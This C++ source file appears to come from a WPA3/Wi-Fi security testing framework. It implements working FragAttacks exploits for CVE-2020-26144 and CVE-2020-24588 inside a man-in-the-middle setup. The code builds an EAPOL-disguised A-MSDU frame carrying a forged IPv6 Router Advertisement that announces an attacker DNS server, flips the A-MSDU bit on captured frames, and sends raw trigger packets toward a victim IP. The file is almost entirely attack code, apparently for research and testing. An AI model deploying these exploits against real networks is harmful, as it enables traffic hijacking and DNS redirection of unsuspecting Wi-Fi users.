#include "attacks/mc_mitm/amsdu/amsdu.h"
#include "net_parser/dot11/dot11_defs.h"
#include <arpa/inet.h>
#include <cerrno>
#include <cstring>
#include <fcntl.h>
#include <netinet/in.h>
#include <sched.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <tins/tins.h>
#include <unistd.h>
#include "attacks/mc_mitm/mc_mitm_hooks.h"
#include "attacks/mc_mitm/wifi_util.h"
#include "logger/log.h"
namespace wpa3_tester::amsdu {
using namespace std;
using namespace Tins;
// Hooks: fire CVE-2020-26144 injection once the MitM is live
namespace {
class AmsduHooks : public McMitmHooks {
    AmsduAttack *attack_;
public:
    explicit AmsduHooks(AmsduAttack *a) : attack_(a) {}
    void on_client_connected(McMitm &) override {
        attack_->schedule_hooks();
    }
};
}
void AmsduAttack::schedule_hooks() {
    if(hook_delay_ms <= 0) {
        fire_hooks();
        return;
    }
    hooks_deadline_ = std::chrono::steady_clock::now() + std::chrono::milliseconds(hook_delay_ms);
    hooks_pending_ = true;
    log(LogLevel::INFO, "A-MSDU hooks scheduled in {} ms", hook_delay_ms);
}
void AmsduAttack::process_pending_hooks() {
    if(!hooks_pending_) return;
    if(std::chrono::steady_clock::now() < hooks_deadline_) return;
    hooks_pending_ = false;
    fire_hooks();
}
void AmsduAttack::fire_hooks() {
    inject_amsdu_26144();
    send_trigger_24588();
}
void AmsduAttack::run(RunStatus &rs, int timeout_sec) {
    if(!victim_ip.empty() && watch_inner_size == 0)
        watch_inner_size = compute_watch_inner_size();
    set_hooks(make_unique<AmsduHooks>(this));
    McMitm::run(rs, timeout_sec);
}
// CVE-2020-24588 - detect trigger frame, flip A-MSDU bit
bool AmsduAttack::is_trigger_frame(const frame_raw_t &raw) const {
    if(watch_inner_size == 0 || cve24588_flipped_) return false;
    if(client_state.get_state() < ClientState::GotMitm) return false;
    const uint16_t rt_len = radiotap::get_rt_len(raw);
    if(!rt_len) return false;
    if(raw.size() < rt_len + 26u) return false;  // need MAC hdr + QoS byte
    const size_t inner = raw.size() - rt_len;
    if(inner != watch_inner_size && inner != watch_inner_size + 4) return false;  // +4: FCS appended by some adapters
    const auto *hdr = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
    if(hdr->type()    != dot11::TYPE_DATA)  return false;
    if(hdr->subtype() != dot11::QOS_DATA)   return false;
    if(!hdr->is_set(dot11::FC1_FROM_DS))    return false;
    if(hdr->is_set(dot11::FC1_TO_DS))       return false;
    return true;
}
void AmsduAttack::flip_amsdu_bit(frame_raw_t &raw) {
    const uint16_t rt_len = radiotap::get_rt_len(raw);
    if(!rt_len) return;
    const size_t qos_off = rt_len + 24u;  // 802.11 MAC header = 24 bytes
    if(raw.size() <= qos_off) return;
    raw[qos_off] |= 0x80;  // A-MSDU Present = bit 7 of QoS Control byte 0
}
void AmsduAttack::handle_rx_real_chan(const frame_raw_t &raw) {
    process_pending_hooks();
    if(is_trigger_frame(raw)) {
        log(LogLevel::INFO, "A-MSDU CVE-2020-24588: trigger frame (inner={}B), flipping A-MSDU bit", watch_inner_size);
        frame_raw_t modified = raw;
        flip_amsdu_bit(modified);
        send_to_rogue(modified);
        cve24588_flipped_ = true;
        return;
    }
    McMitm::handle_rx_real_chan(raw);
}
void AmsduAttack::handle_rx_rogue_chan(const frame_raw_t &raw) {
    process_pending_hooks();
    McMitm::handle_rx_rogue_chan(raw);
}
// CVE-2020-26144 - plaintext EAPOL-looking A-MSDU injection
// A-MSDU subframe:  dst(6) + src(6) + len(2) + data + padding
vector<uint8_t> AmsduAttack::build_subframe(
    const MacAddr &dst, const MacAddr &src,
    const vector<uint8_t> &data, const bool last)
{
    vector<uint8_t> sf;
    sf.insert(sf.end(), dst.bytes.begin(), dst.bytes.end());
    sf.insert(sf.end(), src.bytes.begin(), src.bytes.end());
    uint16_t len = static_cast<uint16_t>(data.size());
    sf.push_back(len >> 8);
    sf.push_back(len & 0xFF);
    sf.insert(sf.end(), data.begin(), data.end());
    if(!last)
        while(sf.size() % 4 != 0) sf.push_back(0);
    return sf;
}
// ICMPv6 RA body (type=134) with RDNSS option, checksum over pseudo-header
vector<uint8_t> AmsduAttack::build_icmpv6_ra(
    const IPv6Address &src, const IPv6Address &dst, const IPv6Address &dns)
{
    vector<uint8_t> body;
    // ICMPv6 RA fixed fields (16 bytes)
    body.push_back(134);    // type = Router Advertisement
    body.push_back(0);      // code
    body.push_back(0);      // checksum hi placeholder
    body.push_back(0);      // checksum lo placeholder
    body.push_back(64);     // hop limit
    body.push_back(0x08);   // O flag (stateless config: use RDNSS)
    body.push_back(0x07);   // router lifetime hi (1800 = 0x0708)
    body.push_back(0x08);   // router lifetime lo
    for(int i = 0; i < 8; i++) body.push_back(0);  // reachable_time + retrans_timer
    // RDNSS option (RFC 8106): type=25, length=3 (3x8=24 bytes)
    body.push_back(25);     // type
    body.push_back(3);      // length in 8-byte units
    body.push_back(0); body.push_back(0);  // reserved
    // lifetime = 1800
    body.push_back(0x00); body.push_back(0x00);
    body.push_back(0x07); body.push_back(0x08);
    for(auto b : dns) body.push_back(b);  // 16-byte DNS IPv6 address
    // ICMPv6 checksum over pseudo-header + body
    vector<uint8_t> pseudo;
    for(auto b : src) pseudo.push_back(b);
    for(auto b : dst) pseudo.push_back(b);
	const uint32_t icmpv6_len = static_cast<uint32_t>(body.size());
    pseudo.push_back(icmpv6_len >> 24 & 0xFF);
    pseudo.push_back(icmpv6_len >> 16 & 0xFF);
    pseudo.push_back(icmpv6_len >> 8 & 0xFF);
    pseudo.push_back( icmpv6_len        & 0xFF);
    pseudo.push_back(0); pseudo.push_back(0); pseudo.push_back(0);
    pseudo.push_back(58);  // next header = ICMPv6
    auto buf = pseudo;
    buf.insert(buf.end(), body.begin(), body.end());
    if(buf.size() % 2 != 0) buf.push_back(0);  // pad to even
    uint32_t sum = 0;
    for(size_t i = 0; i < buf.size(); i += 2)
        sum += static_cast<uint32_t>(buf[i]) << 8 | buf[i + 1];
    while(sum >> 16) sum = (sum & 0xFFFF) + (sum >> 16);
    uint16_t cksum = ~static_cast<uint16_t>(sum);
    body[2] = cksum >> 8;
    body[3] = cksum & 0xFF;
    return body;
}
vector<uint8_t> AmsduAttack::build_amsdu_payload() const {
    // ---- subframe 2: ICMPv6 RA broadcast (last subframe) ----
    static constexpr uint8_t SNAP_IPV6[] = {0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x86, 0xDD};
    const IPv6Address src_v6("fe80::1");
    const IPv6Address dst_v6("ff02::1");
    const IPv6Address dns_v6(attacker_dns_v6);
    auto icmpv6 = build_icmpv6_ra(src_v6, dst_v6, dns_v6);
    // IPv6 header (40 bytes)
    vector<uint8_t> ipv6;
    ipv6.push_back(0x60); ipv6.push_back(0); ipv6.push_back(0); ipv6.push_back(0);
    uint16_t plen = static_cast<uint16_t>(icmpv6.size());
    ipv6.push_back(plen >> 8); ipv6.push_back(plen & 0xFF);
    ipv6.push_back(58);    // next = ICMPv6
    ipv6.push_back(255);   // hop limit
    for(auto b : src_v6) ipv6.push_back(b);
    for(auto b : dst_v6) ipv6.push_back(b);
    ipv6.insert(ipv6.end(), icmpv6.begin(), icmpv6.end());
    vector sf2_data(SNAP_IPV6, SNAP_IPV6 + 8);
    sf2_data.insert(sf2_data.end(), ipv6.begin(), ipv6.end());
    const MacAddr bcast = MacAddr::broadcast();
    const MacAddr ap_mac = ap.get(SK::mac);
    auto sf2 = build_subframe(bcast, ap_mac, sf2_data, true);
    // ---- subframe 1: EAPOL-looking (first 8 bytes = AA AA 03 00 00 00 88 8E) ----
    // dest MAC bytes 0-5 = AA:AA:03:00:00:00 (first 6 bytes of LLC/SNAP EAPOL)
    // src MAC bytes 0-1 = 88:8E               (last 2 bytes of LLC/SNAP EAPOL EtherType)
    const MacAddr sf1_dst("aa:aa:03:00:00:00");
    const MacAddr sf1_src("88:8e:00:00:00:00");
    const vector<uint8_t> sf1_data = {0x00, 0x00, 0x00, 0x00};  // minimal data
    auto sf1 = build_subframe(sf1_dst, sf1_src, sf1_data, false);
    vector<uint8_t> payload;
    payload.insert(payload.end(), sf1.begin(), sf1.end());
    payload.insert(payload.end(), sf2.begin(), sf2.end());
    return payload;
}
void AmsduAttack::inject_amsdu_26144() {
    if(!inject_eapol_amsdu || cve26144_injected_) return;
    cve26144_injected_ = true;
    log(LogLevel::INFO, "A-MSDU CVE-2020-26144: injecting plaintext EAPOL A-MSDU -> real AP (dns={})", attacker_dns_v6);
    const MacAddr ap_mac = ap.get(SK::mac);
    const MacAddr client_mac = client_state.get_mac();
    // QoS Data frame: client -> AP (toDS=1, fromDS=0)
    dot11::MgmtHdr hdr{};
    hdr.fc = {dot11::make_fc0(dot11::TYPE_DATA, dot11::QOS_DATA), dot11::FC1_TO_DS};
    hdr.addr1 = ap_mac;
    hdr.addr2 = client_mac;
    hdr.addr3 = ap_mac;
    frame_raw_t frame(sizeof(hdr) + 2); // +2 for QoS Control
    memcpy(frame.data(), &hdr, sizeof(hdr));
    // A-MSDU Present = bit 7 of QoS Control byte 0 (LE: 0x0080)
    frame[sizeof(hdr)] = 0x80;
    frame[sizeof(hdr) + 1] = 0x00;
    const auto payload = build_amsdu_payload();
    frame.insert(frame.end(), payload.begin(), payload.end());
    send_to_real(ensure_radiotap(frame));
}
// CVE-2020-24588 - trigger packet sender (C++ raw socket)
uint16_t AmsduAttack::ip_checksum(const uint8_t *buf, const size_t len) {
    uint32_t sum = 0;
    for(size_t i = 0; i + 1 < len; i += 2)
        sum += static_cast<uint32_t>(buf[i]) << 8 | buf[i + 1];
    if(len & 1) sum += static_cast<uint32_t>(buf[len - 1]) << 8;
    while(sum >> 16) sum = (sum & 0xFFFF) + (sum >> 16);
    return ~static_cast<uint16_t>(sum);
}
size_t AmsduAttack::compute_watch_inner_size() const {
    const auto payload = build_amsdu_payload();
    // sf1 = dst(6)+src(6)+len(2)+data(4) = 18 B, padded to 20 (18%4==2, not last)
    const size_t sf2_size = payload.size() - 20;
    // inner = MAC_hdr(24)+QoS(2)+CCMP_hdr(8)+LLC/SNAP(8)+IP_hdr(20)+TCP_hdr(20)+sf2+CCMP_MIC(8)
    return 90 + sf2_size;
}
void AmsduAttack::send_trigger_24588() {
    if(victim_ip.empty() || cve24588_flipped_) return;
    log(LogLevel::INFO, "A-MSDU CVE-2020-24588: sending {} trigger packets to {}", trigger_count, victim_ip);
    // TCP payload = sf2 (bytes [20..] of full A-MSDU payload)
    const auto full = build_amsdu_payload();
    const vector sf2(full.begin() + 20, full.end());
    struct sockaddr_in dst{};
    dst.sin_family = AF_INET;
    if(inet_pton(AF_INET, victim_ip.c_str(), &dst.sin_addr) != 1) {
        log(LogLevel::ERROR, "A-MSDU CVE-2020-24588: invalid victim_ip '{}'", victim_ip);
        return;
    }
    // dst.sin_addr.s_addr is in network byte order (big-endian)
    const uint8_t *dst_b = reinterpret_cast<const uint8_t *>(&dst.sin_addr.s_addr);
    // Trigger must originate on the AP's side of the link, otherwise it never
    // traverses the real AP (root netns has no route to the client subnet).
    const std::string src_ip = ap[SK::ip_addr].value_or("172.16.100.1");
    uint8_t src_b[4] = {172, 16, 100, 1};
    {
        struct in_addr sa{};
        if(inet_pton(AF_INET, src_ip.c_str(), &sa) == 1)
            memcpy(src_b, reinterpret_cast<const uint8_t *>(&sa.s_addr), 4);
        else
            log(LogLevel::WARNING, "A-MSDU CVE-2020-24588: invalid AP ip_addr '{}', using 172.16.100.1", src_ip);
    }
    const uint16_t total_len = static_cast<uint16_t>(40 + sf2.size());  // IP(20)+TCP(20)+sf2
    vector<uint8_t> pkt;
    pkt.reserve(total_len);
    auto w16 = [&](uint16_t v) { pkt.push_back(v >> 8); pkt.push_back(v & 0xFF); };
    // IP header
    pkt.push_back(0x45);           // ver=4, ihl=5
    pkt.push_back(0x00);           // dscp/ecn
    w16(total_len);
    w16(34);                       // id=34: A-MSDU subframe-1 length field = IP.id
    w16(0x4000);                   // DF, frag_offset=0
    pkt.push_back(64);             // ttl
    pkt.push_back(6);              // proto=TCP
    pkt.push_back(0); pkt.push_back(0);  // checksum placeholder
    pkt.insert(pkt.end(), src_b, src_b + 4);
    pkt.insert(pkt.end(), dst_b, dst_b + 4);
    const uint16_t ip_cs = ip_checksum(pkt.data(), 20);
    pkt[10] = ip_cs >> 8; pkt[11] = ip_cs & 0xFF;
    // TCP header
    const size_t tcp_off = pkt.size();
    w16(12345);  // sport
    w16(80);     // dport
    for(int i = 0; i < 8; i++) pkt.push_back(0);  // seq + ack = 0
    pkt.push_back(0x50);  // data_offset=5 (20 B)
    pkt.push_back(0x02);  // SYN
    w16(65535);           // window
    pkt.push_back(0); pkt.push_back(0);  // checksum placeholder
    w16(0);               // urgent
    pkt.insert(pkt.end(), sf2.begin(), sf2.end());
    // TCP checksum over pseudo-header
    const uint16_t tcp_len = static_cast<uint16_t>(20 + sf2.size());
    vector<uint8_t> pseudo;
    pseudo.insert(pseudo.end(), src_b, src_b + 4);
    pseudo.insert(pseudo.end(), dst_b, dst_b + 4);
    pseudo.push_back(0); pseudo.push_back(6);
    pseudo.push_back(tcp_len >> 8); pseudo.push_back(tcp_len & 0xFF);
    pseudo.insert(pseudo.end(), pkt.begin() + static_cast<ptrdiff_t>(tcp_off), pkt.end());
    if(pseudo.size() & 1) pseudo.push_back(0);
    const uint16_t tcp_cs = ip_checksum(pseudo.data(), pseudo.size());
    pkt[tcp_off + 16] = tcp_cs >> 8;
    pkt[tcp_off + 17] = tcp_cs & 0xFF;
    // Send from inside the AP's network namespace so the packet is routed
    // through the real AP and encrypted towards the victim.
    const std::string ap_netns = ap[SK::netns].value_or("");
    int nfd = -1;
    if(!ap_netns.empty()) {
        nfd = open(("/var/run/netns/" + ap_netns).c_str(), O_RDONLY | O_CLOEXEC);
        if(nfd < 0)
            log(LogLevel::ERROR, "A-MSDU CVE-2020-24588: cannot open netns '{}': {}", ap_netns, strerror(errno));
    }
    const pid_t pid = fork();
    if(pid == 0) {
        if(nfd >= 0 && setns(nfd, CLONE_NEWNET) != 0) _exit(10);
        const int fd = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
        if(fd < 0) _exit(11);
        constexpr int on = 1;
        setsockopt(fd, IPPROTO_IP, IP_HDRINCL, &on, sizeof(on));
        int sent = 0;
        for(int i = 0; i < trigger_count; ++i) {
            if(sendto(fd, pkt.data(), pkt.size(), 0,
                   reinterpret_cast<const sockaddr *>(&dst), sizeof(dst)) >= 0)
                sent++;
        }
        close(fd);
        _exit(sent == trigger_count ? 0 : 12);
    }
    if(nfd >= 0) close(nfd);
    if(pid < 0) {
        log(LogLevel::ERROR, "A-MSDU CVE-2020-24588: fork failed: {}", strerror(errno));
        return;
    }
    int status = 0;
    waitpid(pid, &status, 0);
    if(!WIFEXITED(status) || WEXITSTATUS(status) != 0)
        log(LogLevel::ERROR, "A-MSDU CVE-2020-24588: trigger send failed in netns '{}' (status={})",
            ap_netns, WIFEXITED(status) ? WEXITSTATUS(status) : -1);
    else
        log(LogLevel::INFO, "A-MSDU CVE-2020-24588: sent {} trigger packets src={} netns={}",
            trigger_count, src_ip, ap_netns.empty() ? "root" : ap_netns);
}
}
